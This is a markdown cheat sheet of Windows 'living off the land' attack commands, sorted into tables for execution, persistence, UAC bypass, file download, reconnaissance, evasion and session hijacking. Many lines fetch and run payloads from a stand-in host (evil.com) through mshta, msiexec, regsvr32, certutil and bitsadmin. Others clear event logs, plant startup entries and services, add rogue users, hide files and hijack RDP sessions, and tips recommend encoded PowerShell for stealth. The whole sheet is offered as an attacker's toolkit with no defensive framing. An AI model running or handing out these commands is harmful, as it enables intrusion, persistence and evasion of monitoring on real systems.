# 🛠️ LotL (Living off the Land) Techniques Cheat Sheet

## 📚 Table of Contents

* [Execution](#-execution)
* [Persistence](#-persistence)
* [Privilege Escalation / UAC Bypass](#-privilege-escalation--uac-bypass)
* [File Download / Transfer](#-file-download--transfer)
* [Reconnaissance](#-reconnaissance)
* [Network Operations](#-network-operations)
* [File System Operations](#-file-system-operations)
* [Evasion / Defense Evasion](#-evasion--defense-evasion)
* [System Control](#-system-control)
* [Data Manipulation](#-data-manipulation)
* [Session Management](#-session-management)
* [Miscellaneous](#-miscellaneous)
* [Pro Tips](#-pro-tips)

---

## ⚙️ Execution

| Command                                                   | Usage                              |
| --------------------------------------------------------- | ---------------------------------- |
| `powershell -c <command>`                                 | Execute PowerShell commands        |
| `cmd /c <command>`                                        | Run basic shell commands           |
| `mshta http://evil.com/mal.hta`                           | Execute HTA files                  |
| `rundll32.exe evil.dll,EntryPoint`                        | Load malicious DLLs                |
| `msiexec /q /i http://evil.com/payload.msi`               | Install payloads silently          |
| `wmic process call create "cmd.exe /c evil.exe"`          | Spawn processes via WMI            |
| `forfiles /p c:\ /c "cmd /c evil.exe"`                    | Loop execution                     |
| `pcalua -a evil.exe`                                      | Escalate via program compatibility |
| `regsvr32 /s /u /i:http://evil.com/script.sct scrobj.dll` | Run scripts via DLL                |
| `cmstp /ni /s evil.inf`                                   | Execute INF files                  |
| `wscript script.vbs`                                      | Run VBScripts                      |
| `cscript script.vbs`                                      | Run scripts silently               |
| `start cmd /c evil.exe`                                   | Launch in new window               |
| `runas /user:hacker cmd.exe`                              | Use alternate credentials          |
| `wusa evil.msu /quiet`                                    | Install updates with payloads      |

---

## 🔁 Persistence

| Command                                                    | Usage                       |
| ---------------------------------------------------------- | --------------------------- |
| `schtasks /create /tn "Task" /tr "cmd.exe" /sc daily`      | Schedule daily tasks        |
| `reg add HKCU\Software\Run /v Evil /t REG_SZ /d "cmd.exe"` | Add to startup              |
| `sc create EvilService binpath= "cmd.exe /c evil.exe"`     | Create persistent service   |
| `at 12:00 cmd.exe /c evil.exe`                             | Legacy task scheduling      |
| `mofcomp evil.mof`                                         | Persist via WMI             |
| `assoc .txt=evil.exe`                                      | Hijack file associations    |
| `ftype txtfile=evil.exe "%1"`                              | Link file types to payloads |
| `bcdedit /set {default} safeboot network`                  | Alter boot config           |

---

## 🔐 Privilege Escalation / UAC Bypass

| Command              | Usage                    |
| -------------------- | ------------------------ |
| `eventvwr`           | Bypass UAC via registry  |
| `fodhelper`          | Elevate silently         |
| `sdclt /kickoffelev` | Trigger elevated process |

---

## 📥 File Download / Transfer

| Command                                                                                   | Usage               |
| ----------------------------------------------------------------------------------------- | ------------------- |
| `bitsadmin /transfer job /download /priority normal http://evil.com/file.exe C:\file.exe` | Download files      |
| `certutil -urlcache -f http://evil.com/file.exe file.exe`                                 | Fetch files         |
| `IWR -Uri http://evil.com/file -OutFile file.exe`                                         | PowerShell download |
| `certutil -decode encoded.txt decoded.exe`                                                | Decode base64 files |

---

## 🔍 Reconnaissance

| Command                         | Usage                       |
| ------------------------------- | --------------------------- |
| `wmic process list`             | List processes              |
| `net user /add hacker password` | Create users                |
| `netstat -ano`                  | Show network connections    |
| `ipconfig /all`                 | Display network config      |
| `whoami /all`                   | Check user privileges       |
| `systeminfo`                    | Get system details          |
| `tasklist /v`                   | List processes with details |
| `dir /s /b c:\ > files.txt`     | Enumerate files             |
| `findstr /si password *.txt`    | Search for creds            |
| `type secret.txt`               | Read file contents          |
| `arp -a`                        | Local network info          |
| `route print`                   | View routing table          |
| `nbtstat -A 192.168.1.1`        | NetBIOS recon               |
| `driverquery`                   | List drivers                |
| `fsutil fsinfo drives`          | List drives                 |
| `gpresult /r`                   | Show group policy           |
| `netdom query dc`               | Domain controller info      |
| `nltest /dsgetdc:domain`        | Domain trust details        |
| `dsquery * -limit 0`            | Query AD objects            |
| `query user`                    | List user sessions          |

---

## 🌐 Network Operations

| Command                                                                                        | Usage              |
| ---------------------------------------------------------------------------------------------- | ------------------ |
| `netsh interface portproxy add v4tov4 listenport=80 connectport=8080 connectaddress=127.0.0.1` | Port forwarding    |
| `ping -n 10 192.168.1.1`                                                                       | Test connectivity  |
| `tracert 8.8.8.8`                                                                              | Trace network path |
| `pathping 8.8.8.8`                                                                             | Analyze latency    |
| `mstsc /v:192.168.1.1`                                                                         | Remote desktop     |

---

## 📂 File System Operations

| Command                                     | Usage                |
| ------------------------------------------- | -------------------- |
| `copy evil.exe c:\windows\temp`             | Copy files           |
| `move evil.exe c:\windows\system32`         | Move files           |
| `del evidence.txt`                          | Delete files         |
| `echo PAYLOAD > evil.bat`                   | Create files         |
| `attrib +h evil.exe`                        | Hide files           |
| `icacls file.exe /grant hacker:f`           | Modify permissions   |
| `takeown /f file.exe`                       | Take ownership       |
| `net share evil=c:\evil /grant:hacker,full` | Share files          |
| `mkdir c:\hidden`                           | Create directories   |
| `rmdir /s /q c:\evidence`                   | Remove directories   |
| `ren evil.exe legit.exe`                    | Rename files         |
| `xcopy evil.exe c:\windows /h /c`           | Copy with attributes |
| `robocopy c:\source c:\dest evil.exe /mir`  | Mirror directories   |
| `replace evil.exe c:\windows /u`            | Replace files        |
| `expand evil.cab -F:* c:\dest`              | Extract CAB files    |
| `makecab evil.exe evil.cab`                 | Compress to CAB      |
| `extrac32 evil.cab`                         | Extract files        |

---

## 🕵️ Evasion / Defense Evasion

| Command                                                 | Usage                      |
| ------------------------------------------------------- | -------------------------- |
| `powershell -enc <base64>`                              | Encode payloads            |
| `wevtutil cl System`                                    | Clear logs                 |
| `eventcreate /t ERROR /id 100 /l APPLICATION /d "Fake"` | Create fake logs           |
| `powercfg /hibernate off`                               | Disable hibernate logs     |
| `subst z: c:\evil`                                      | Map drives for obfuscation |

---

## 🧠 System Control

| Command                          | Usage                 |
| -------------------------------- | --------------------- |
| `taskkill /im process.exe /f`    | Kill processes        |
| `shutdown /r /t 0`               | Reboot system         |
| `diskpart`                       | Manage disks          |
| `chkdsk c: /f`                   | Check disk            |
| `sfc /scannow`                   | Scan system files     |
| `syskey`                         | Enable SAM encryption |
| `vssadmin create shadow /for=c:` | Create shadow copies  |

---

## 🔄 Data Manipulation

| Command                         | Usage                    |
| ------------------------------- | ------------------------ |
| `comp file1 file2`              | Compare files            |
| `fc file1 file2`                | Compare file differences |
| `sort < input.txt > output.txt` | Sort data                |
| `cipher /e file.txt`            | Encrypt files            |

---

## 👥 Session Management

| Command                 | Usage          |
| ----------------------- | -------------- |
| `qwinsta`               | List sessions  |
| `rwinsta 1`             | Reset session  |
| `tscon 1 /dest:console` | Hijack session |
| `tskill processname`    | Kill tasks     |
| `logoff 1`              | End session    |

---

## 🧩 Miscellaneous

| Command                                           | Usage                  |
| ------------------------------------------------- | ---------------------- |
| `auditpol /set /category:"Logon" /success:enable` | Set audit policy       |
| `secedit /export /cfg config.txt`                 | Export security config |
| `psr /start /output record.zip /sc 1`             | Record screen          |
| `explorer c:\evil`                                | Open explorer          |
| `control`                                         | Launch control panel   |
| `msg * "Warning"`                                 | Send messages          |
| `set PATH=%PATH%;C:\evil`                         | Modify PATH            |

---

## 💡 Pro Tips

* Combine `powershell -enc` with `cmd /c` for stealth
* Use `whoami /all` to confirm privileges
* Test in a sandbox — some commands may disrupt live systems

